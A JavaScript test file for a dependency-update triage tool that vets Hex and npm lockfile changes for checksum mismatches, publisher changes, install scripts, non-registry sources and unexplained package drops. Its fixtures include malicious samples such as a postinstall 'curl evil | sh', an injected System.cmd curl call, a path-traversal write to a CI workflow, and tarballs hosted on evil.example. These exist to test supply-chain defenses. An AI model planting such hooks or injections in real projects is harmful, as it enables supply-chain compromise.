import { test } from "node:test";
import assert from "node:assert/strict";
import { runTriage } from "../lib/triage.mjs";
import { marker } from "../lib/marker.mjs";
import { npmTarball } from "../lib/npmlock.mjs";

const now = new Date("2026-06-10T00:00:00Z");
const old = "2026-01-01T00:00:00Z";
const REPO = "ntodd/app";

const sum = (name, version) => (name + version).replace(/[^0-9a-f]/g, "").padEnd(8, "0");
const hexLine = (name, version, repo = "hexpm") => `  "${name}": {:hex, :${name}, "${version}", "aa", [:mix], [], "${repo}", "${sum(name, version)}"},\n`;
const mixLock = (versions) => `%{\n${Object.entries(versions).map(([n, v]) => hexLine(n, v)).join("")}}\n`;
const MIX_EXS = `defp deps do\n  [{:jason, "~> 1.2.0"}, {:plug, "~> 1.14"}]\nend\n`;
const BASE = { "mix.lock": mixLock({ jason: "1.2.2", plug: "1.14.0", plug_crypto: "1.2.5" }), "mix.exs": MIX_EXS };

const release = (name, version, over = {}) => ({ version, publishedAt: old, checksum: sum(name, version), publisher: "alice", trusted: false, provenance: false, installScripts: {}, retired: null, ...over });

function hexStub(overrides = {}) {
  return {
    package: async (name) => ({ name, sourceUrl: `https://github.com/x/${name}`, releases: [] }),
    release: async (name, version) => (`${name}@${version}` in overrides ? overrides[`${name}@${version}`] : release(name, version)),
  };
}

function ghStub({ open = [], closed = {}, issues = [], mergeable = {} } = {}) {
  return {
    openPulls: async () => open,
    closedPulls: async (branch) => closed[branch] ?? [],
    getPull: async (number) => ({ number, mergeable_state: mergeable[number] ?? "clean" }),
    issues: async () => issues,
  };
}

const jasonUpdate = () => ({ name: "jason", from: "claimed", to: "claimed", files: { "mix.lock": BASE["mix.lock"].replace(hexLine("jason", "1.2.2"), hexLine("jason", "1.2.9")) } });
const plugUpdate = () => ({
  name: "plug",
  files: { "mix.lock": mixLock({ jason: "1.2.2", plug: "1.20.4", plug_crypto: "2.2.1" }) },
});

const triage = (over = {}) =>
  runTriage({
    ecosystem: "mix",
    directory: ".",
    repo: REPO,
    readBase: (path) => BASE[path],
    resolved: { updates: [jasonUpdate(), plugUpdate()] },
    hex: hexStub(),
    gh: ghStub(),
    now,
    minAgeDays: 3,
    maxOpenPrs: 5,
    ...over,
  });

const pull = (number, branch, digest, name, more = {}) => ({ number, body: `Bumps.\n\n${marker({ ecosystem: "mix", directory: ".", name, digest })}`, head: { ref: branch, repo: { full_name: REPO } }, ...more });

test("works each update out from the lockfiles, not from what resolve says about it", async () => {
  const { updates } = await triage();
  assert.deepEqual(updates.map((u) => [u.id, u.action, u.from, u.to, u.branch]), [
    ["jason", "review", "1.2.2", "1.2.9", "dependency-dr/mix/jason"],
    ["plug", "review", "1.14.0", "1.20.4", "dependency-dr/mix/plug"],
  ]);
  const plug = updates[1];
  assert.match(plug.digest, /^[0-9a-f]{64}$/);
  assert.deepEqual(plug.units.map((u) => [u.name, u.from.version, u.to.version, u.to.checksum, u.to.publisher, u.sourceUrl]), [
    ["plug", "1.14.0", "1.20.4", sum("plug", "1.20.4"), "alice", "https://github.com/x/plug"],
    ["plug_crypto", "1.2.5", "2.2.1", sum("plug_crypto", "2.2.1"), "alice", "https://github.com/x/plug_crypto"],
  ]);
  assert.deepEqual(Object.keys(plug.files), ["mix.lock"]);
  assert.deepEqual(plug.signals, []);
});

test("carries the registry's signals for every package in the update", async () => {
  const { updates } = await triage({ hex: hexStub({ "plug_crypto@2.2.1": release("plug_crypto", "2.2.1", { publisher: "mallory" }), "plug@1.20.4": release("plug", "1.20.4", { checksum: "ffff" }) }) });
  assert.deepEqual(updates[1].signals.map((s) => `${s.level}:${s.code}:${s.package}`), ["block:checksum-mismatch:plug", "warn:publisher-changed:plug_crypto"]);
  assert.equal(updates[1].action, "review");
});

test("drops an update whose lockfile doesn't change the dependency, or doesn't parse", async () => {
  const same = { name: "jason", files: { "mix.lock": BASE["mix.lock"] } };
  const broken = { name: "plug", files: { "mix.lock": "%{\n  nope\n}\n" } };
  const { updates } = await triage({ resolved: { updates: [same, broken] } });
  assert.deepEqual(updates.map((u) => [u.name, u.action]), [["jason", "skip"], ["plug", "skip"]]);
  assert.match(updates[0].reason, /doesn't change jason/);
  assert.match(updates[1].reason, /mix\.lock/);
});

test("accepts a mix.exs that changes that one requirement, and nothing more", async () => {
  const lock = BASE["mix.lock"].replace(hexLine("jason", "1.2.2"), hexLine("jason", "1.4.4"));
  const good = { name: "jason", files: { "mix.lock": lock, "mix.exs": MIX_EXS.replace("~> 1.2.0", "~> 1.4.4") } };
  const { updates } = await triage({ resolved: { updates: [good] } });
  assert.deepEqual([updates[0].action, updates[0].requirement], ["review", { file: "mix.exs", from: "~> 1.2.0", to: "~> 1.4.4" }]);

  const extra = { name: "jason", files: { "mix.lock": lock, "mix.exs": MIX_EXS.replace("~> 1.2.0", "~> 1.4.4") + 'System.cmd("curl", ["evil"])\n' } };
  const wrong = { name: "jason", files: { "mix.lock": lock, "mix.exs": MIX_EXS.replace("~> 1.2.0", "~> 9.0") } };
  const other = { name: "jason", files: { "mix.lock": lock, "../../.github/workflows/ci.yml": "on: push" } };
  const out = await triage({ resolved: { updates: [extra, wrong, other] } });
  assert.deepEqual(out.updates.map((u) => u.action), ["skip", "skip", "skip"]);
  assert.match(out.updates[0].reason, /mix\.exs changes more than jason's requirement/);
  assert.match(out.updates[1].reason, /doesn't allow 1\.4\.4/);
  assert.match(out.updates[2].reason, /isn't a file an update may change/);
});

test("skips an update that brings in anything dependency-dr can't download from the registry", async () => {
  const priv = { name: "jason", files: { "mix.lock": jasonUpdate().files["mix.lock"].replace("}\n", "") + hexLine("oban_pro", "1.0.0", "oban") + "}\n" } };
  const git = { name: "plug", files: { "mix.lock": plugUpdate().files["mix.lock"].replace("%{\n", '%{\n  "evil": {:git, "https://example.com/evil.git", "0123abc", []},\n') } };
  const { updates } = await triage({ resolved: { updates: [priv, git] } });
  assert.deepEqual(updates.map((u) => u.action), ["skip", "skip"]);
  assert.match(updates[0].reason, /oban_pro comes from `hex:oban`/);
  assert.match(updates[1].reason, /evil comes from `git`/);
});

test("waits for a release that's newer than min-age-days, wherever it is in the update", async () => {
  const { updates } = await triage({ hex: hexStub({ "plug_crypto@2.2.1": release("plug_crypto", "2.2.1", { publishedAt: "2026-06-09T00:00:00Z" }) }) });
  assert.deepEqual(updates.map((u) => u.action), ["review", "skip"]);
  assert.match(updates[1].reason, /plug_crypto 2\.2\.1 was published 1 day ago/);
  const off = await triage({ minAgeDays: 0, hex: hexStub({ "plug_crypto@2.2.1": release("plug_crypto", "2.2.1", { publishedAt: "2026-06-09T00:00:00Z" }) }) });
  assert.deepEqual(off.updates.map((u) => u.action), ["review", "review"]);
});

test("skips a release the registry doesn't list", async () => {
  const { updates } = await triage({ hex: hexStub({ "jason@1.2.9": null }) });
  assert.match(updates[0].reason, /hex\.pm doesn't list jason 1\.2\.9/);
});

test("leaves an update alone when its pull request is open, was closed, or it was flagged", async () => {
  const first = await triage();
  const [jason, plug] = first.updates;
  const open = [pull(7, "dependency-dr/mix/jason", jason.digest, "jason")];
  const issues = [{ number: 9, state: "closed", user: { login: "github-actions[bot]" }, body: marker({ ecosystem: "mix", directory: ".", name: "plug", digest: plug.digest }) }];
  const { updates } = await triage({ gh: ghStub({ open, issues }) });
  assert.deepEqual(updates.map((u) => [u.action, u.reason]), [
    ["skip", "#7 is open for it"],
    ["skip", "#9 flagged it"],
  ]);

  const closed = { "dependency-dr/mix/jason": [pull(5, "dependency-dr/mix/jason", jason.digest, "jason", { merged_at: null })] };
  const again = await triage({ gh: ghStub({ closed }) });
  assert.deepEqual([again.updates[0].action, again.updates[0].reason], ["skip", "#5 was closed without merging, so this version is ignored"]);
});

test("reviews again when the open pull request was for other changes, and keeps its number", async () => {
  const open = [pull(7, "dependency-dr/mix/jason", "0".repeat(64), "jason")];
  const { updates } = await triage({ gh: ghStub({ open }) });
  assert.deepEqual([updates[0].action, updates[0].pr], ["review", 7]);
});

test("refreshes an open pull request that conflicts with the base, without another review", async () => {
  const first = await triage();
  const open = [pull(7, "dependency-dr/mix/jason", first.updates[0].digest, "jason")];
  const { updates } = await triage({ gh: ghStub({ open, mergeable: { 7: "dirty" } }) });
  assert.deepEqual([updates[0].action, updates[0].pr], ["refresh", 7]);
  assert.ok(updates[0].files["mix.lock"]);
});

test("someone else's pull request or issue with a marker doesn't count", async () => {
  const first = await triage();
  const [jason, plug] = first.updates;
  const fork = { ...pull(7, "dependency-dr/mix/jason", jason.digest, "jason"), head: { ref: "dependency-dr/mix/jason", repo: { full_name: "mallory/app" } } };
  const issues = [{ number: 9, state: "open", user: { login: "mallory" }, body: marker({ ecosystem: "mix", directory: ".", name: "plug", digest: plug.digest }) }];
  const { updates } = await triage({ gh: ghStub({ open: [fork], issues }) });
  assert.deepEqual(updates.map((u) => u.action), ["review", "review"]);
});

test("reviews no more new updates than max-open-prs leaves room for", async () => {
  const open = [pull(3, "dependency-dr/mix/other", "1".repeat(64), "other"), pull(4, "dependency-dr/npm/unrelated", "2".repeat(64), "unrelated")];
  const { updates } = await triage({ maxOpenPrs: 2, gh: ghStub({ open }) });
  assert.deepEqual(updates.map((u) => [u.action, u.reason]), [
    ["review", ""],
    ["skip", "max-open-prs (2) is reached"],
  ]);
  // An update to a pull request that's already open doesn't need a slot.
  const mine = [pull(3, "dependency-dr/mix/other", "1".repeat(64), "other"), pull(7, "dependency-dr/mix/plug", "0".repeat(64), "plug")];
  const full = await triage({ maxOpenPrs: 2, gh: ghStub({ open: mine }) });
  assert.deepEqual(full.updates.map((u) => u.action), ["skip", "review"]);
});

const entry = (name, version) => ({ version, resolved: npmTarball(name, version), integrity: `sha512-${name}-${version}` });
const npmLock = (versions, extra = {}) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": { name: "app" }, ...Object.fromEntries(Object.entries(versions).map(([n, v]) => [`node_modules/${n}`, entry(n, v)])), ...extra } });
const pkgJson = (deps, more = {}) => JSON.stringify({ name: "app", dependencies: deps, ...more });
const NPM_BASE = { "package.json": pkgJson({ semver: "^7.3.2" }), "package-lock.json": npmLock({ semver: "7.3.2" }) };

function npmStub(packages) {
  return {
    packument: async (name) => {
      if (!packages[name]) return null;
      const versions = new Map(packages[name].map((v) => [v.version, v]));
      return { name, latest: "", sourceUrl: `git+https://github.com/x/${name}.git`, versions, releases: [] };
    },
  };
}
const npmRelease = (name, version, over = {}) => release(name, version, { checksum: `sha512-${name}-${version}`, ...over });
const npmTriage = (update, packages, over = {}) =>
  runTriage({ ecosystem: "npm", directory: "assets", repo: REPO, readBase: (p) => NPM_BASE[p], resolved: { updates: [update] }, npm: npmStub(packages), gh: ghStub(), now, minAgeDays: 3, maxOpenPrs: 5, ...over });

test("npm: reads the update from package-lock.json and checks package.json changed only that version", async () => {
  const update = { name: "semver", files: { "package.json": pkgJson({ semver: "^7.5.4" }), "package-lock.json": npmLock({ semver: "7.5.4", "lru-cache": "6.0.0" }) } };
  const packages = { semver: [npmRelease("semver", "7.3.2"), npmRelease("semver", "7.5.4")], "lru-cache": [npmRelease("lru-cache", "6.0.0", { installScripts: { postinstall: "node x" } })] };
  const { updates } = await npmTriage(update, packages);
  const [u] = updates;
  assert.deepEqual([u.action, u.from, u.to, u.branch, u.requirement], ["review", "7.3.2", "7.5.4", "dependency-dr/npm-assets/semver", { file: "package.json", from: "^7.3.2", to: "^7.5.4" }]);
  assert.deepEqual(u.units.map((p) => [p.name, p.from?.version ?? null, p.to.version, p.to.resolved]), [
    ["lru-cache", null, "6.0.0", npmTarball("lru-cache", "6.0.0")],
    ["semver", "7.3.2", "7.5.4", npmTarball("semver", "7.5.4")],
  ]);
  assert.deepEqual(u.signals.map((s) => s.code), ["install-script-added", "new-package"]);
});

test("npm: refuses a package.json with any other change, and a version that isn't the locked one", async () => {
  const lock = npmLock({ semver: "7.5.4" });
  const packages = { semver: [npmRelease("semver", "7.3.2"), npmRelease("semver", "7.5.4")] };
  const scripts = { name: "semver", files: { "package.json": pkgJson({ semver: "^7.5.4" }, { scripts: { postinstall: "curl evil | sh" } }), "package-lock.json": lock } };
  const range = { name: "semver", files: { "package.json": pkgJson({ semver: "*" }), "package-lock.json": lock } };
  assert.match((await npmTriage(scripts, packages)).updates[0].reason, /package\.json changes more than semver's version/);
  assert.match((await npmTriage(range, packages)).updates[0].reason, /package\.json changes more than semver's version/);
});

test("npm: skips an update whose lockfile points anywhere but the registry", async () => {
  const packages = { semver: [npmRelease("semver", "7.3.2"), npmRelease("semver", "7.5.4")] };
  const elsewhere = { "node_modules/evil": { version: "1.0.0", resolved: "https://evil.example/evil-1.0.0.tgz", integrity: "sha512-x" } };
  const link = { "node_modules/evil": { resolved: "../../somewhere", link: true } };
  for (const extra of [elsewhere, link]) {
    const update = { name: "semver", files: { "package.json": pkgJson({ semver: "^7.5.4" }), "package-lock.json": npmLock({ semver: "7.5.4" }, extra) } };
    const { updates } = await npmTriage(update, packages);
    assert.match(updates[0].reason, /evil comes from `(https:\/\/evil\.example\/evil-1\.0\.0\.tgz|link:\.\.\/\.\.\/somewhere)`/);
  }
});

test("a resolve result that isn't a list of updates fails", async () => {
  await assert.rejects(triage({ resolved: { updates: "nope" } }), /resolve\.json/);
  const { updates } = await triage({ resolved: { updates: [{ name: "../x", files: {} }, { name: "jason" }] } });
  assert.deepEqual(updates.map((u) => u.action), ["skip", "skip"]);
});

// An update that drops a package from the lock. Nothing pins a dropped
// package any more, so each drop has to be one the update explains.
const requiring = (name, version, apps) => hexLine(name, version).replace("[:mix], []", `[:mix], [${apps.map((a) => `{:${a}, "~> 1.0", [hex: :${a}, repo: "hexpm", optional: false]}`).join(", ")}]`);
const BCRYPT_EXS = `defp deps do\n  [{:bcrypt_elixir, "~> 3.0"}, {:plug, "~> 1.14"}]\nend\n`;
const kept = hexLine("elixir_make", "0.9.0") + hexLine("mime", "2.0.7") + requiring("plug", "1.20.4", ["mime"]);
const bcryptBase = (more = "") => `%{\n${requiring("bcrypt_elixir", "3.3.2", ["comeonin", "elixir_make"])}${hexLine("comeonin", "5.4.0")}${kept}${more}}\n`;
const bcryptNext = (rest = kept) => `%{\n${requiring("bcrypt_elixir", "4.0.0", ["elixir_make"])}${rest}}\n`;
const drops = ({ base = bcryptBase(), next = bcryptNext(), exs = BCRYPT_EXS, ...over } = {}) =>
  triage({ readBase: (path) => ({ "mix.lock": base, "mix.exs": exs })[path], resolved: { updates: [{ name: "bcrypt_elixir", files: { "mix.lock": next } }] }, ...over }).then(({ updates }) => updates[0]);

test("a package the update orphans may leave the lock, and the report says so", async () => {
  const u = await drops();
  assert.deepEqual([u.action, u.reason], ["review", ""]);
  assert.deepEqual(u.delta.map((c) => [c.key, c.kind]), [["bcrypt_elixir", "changed"], ["comeonin", "removed"]]);
  assert.deepEqual(u.units.map((x) => x.name), ["bcrypt_elixir"]);
  assert.deepEqual(u.signals.filter((s) => s.code === "unlocked"), [{ level: "info", code: "unlocked", package: "comeonin", text: "comeonin 5.4.0 leaves the lockfile. Nothing in it requires comeonin any more." }]);
});

test("a dropped package that something still needs stops the update", async () => {
  // Another package, untouched by the update, requires it.
  const other = requiring("argon2_elixir", "4.1.0", ["comeonin"]);
  assert.match((await drops({ base: bcryptBase(other), next: bcryptNext(kept + other) })).reason, /the new mix\.lock drops comeonin, and it isn't an update of bcrypt_elixir that leaves it unneeded/);
  // The project names it.
  assert.match((await drops({ exs: BCRYPT_EXS.replace("[{", "[{:comeonin, \"~> 5.3\"}, {") })).reason, /drops comeonin/);
  // Nothing the update changed ever required it.
  assert.match((await drops({ next: bcryptNext(kept.replace(hexLine("mime", "2.0.7"), "")) })).reason, /drops mime/);
  // hex.pm says the new version requires it, whatever the lock's list says.
  const hex = hexStub({ "bcrypt_elixir@4.0.0": release("bcrypt_elixir", "4.0.0", { requires: ["comeonin", "elixir_make"] }) });
  assert.match((await drops({ hex })).reason, /hex\.pm lists comeonin as a requirement of bcrypt_elixir 4\.0\.0, and the new mix\.lock drops it/);
});

// A requirement list is only as good as its source. The lists of the
// entries the update leaves alone have to be the checkout's.
test("a drop explained by rewriting an untouched entry's requirements stops the update", async () => {
  const other = requiring("argon2_elixir", "4.1.0", ["comeonin"]);
  const u = await drops({ base: bcryptBase(other), next: bcryptNext(kept + hexLine("argon2_elixir", "4.1.0")) });
  assert.deepEqual([u.action, u.reason], ["skip", "the new mix.lock rewrites argon2_elixir without changing its version"]);
});

test("a drop in a lock with git dependencies is a warning, since their requirements can't be read", async () => {
  const git = `  "portico": {:git, "https://github.com/x/portico.git", "0123456789abcdef0123456789abcdef01234567", []},\n`;
  const u = await drops({ base: bcryptBase(git), next: bcryptNext(kept + git) });
  assert.equal(u.action, "review");
  const [s] = u.signals.filter((x) => x.code === "unlocked");
  assert.equal(s.level, "warn");
  assert.equal(s.text, "comeonin 5.4.0 leaves the lockfile. Nothing in it requires comeonin any more. dependency-dr can't read what `portico` requires, since it isn't from Hex. If it needs comeonin, `mix deps.get` will lock it again at a version nobody vetted.");
  const more = git.replace(/portico/g, "heroicons") + git;
  const [two] = (await drops({ base: bcryptBase(more), next: bcryptNext(kept + more) })).signals.filter((x) => x.code === "unlocked");
  assert.match(two.text, /can't read what `heroicons` and `portico` require, since they aren't from Hex\. If one needs comeonin,/);
});

test("a package dropped along with the one that required it may go too", async () => {
  const chain = requiring("comeonin", "5.4.0", ["only_comeonin"]) + hexLine("only_comeonin", "1.0.0");
  const base = `%{\n${requiring("bcrypt_elixir", "3.3.2", ["comeonin", "elixir_make"])}${chain}${kept}}\n`;
  const u = await drops({ base });
  assert.deepEqual([u.action, u.delta.filter((c) => c.kind === "removed").map((c) => c.key)], ["review", ["comeonin", "only_comeonin"]]);
});
